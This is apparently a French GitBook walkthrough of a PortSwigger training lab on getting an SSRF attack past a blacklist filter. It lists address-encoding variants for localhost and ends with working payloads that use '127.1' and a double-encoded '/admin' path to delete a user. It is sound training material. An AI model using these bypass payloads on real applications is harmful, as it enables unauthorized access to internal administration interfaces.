---
icon: server
---

# SSRF avec filtre basé sur une blacklist

### SSRF with blacklist-based input filter

{% embed url="https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter" %}

Le laboratoire propose une fonction de vérification de stock qui permet de récupérer des données depuis un système interne.\
L’objectif est d’accéder à l’interface d’administration située sur `http://localhost/admin` et de supprimer l’utilisateur **carlos**.\
Deux mécanismes de défense faibles basés sur blacklist doivent être contournés.

#### Analyse et contournement

Lorsque l’on remplace le paramètre `stockApi` pour pointer directement vers l’admin locale, la requête est refusée :

```
stockApi=https://localhost/admin
```

<figure><img src="../../.gitbook/assets/image (327).png" alt=""><figcaption></figcaption></figure>

Pour contourner la blacklist sur `localhost`, plusieurs variantes d’adresses internes sont testées :

* `https://127.0.0.1`
* `https://127.13.55.222`
* `https://127.0.1`

Ces tentatives échouent également.

On essaye alors des représentations **hexadécimales** ou **décimales** de l’adresse :

* `https://0x7F.0x0.0x1`
* `https://2130706433`

La détection bloque toujours le chemin `/admin`, ce qui indique que la défense cible principalement cette chaîne spécifique.

<figure><img src="../../.gitbook/assets/image (328).png" alt=""><figcaption></figcaption></figure>

```javascript
stockApi=http://127.1/%2561dmin
stockApi=http://127.1/%2561dmin/delete?username=carlos
```
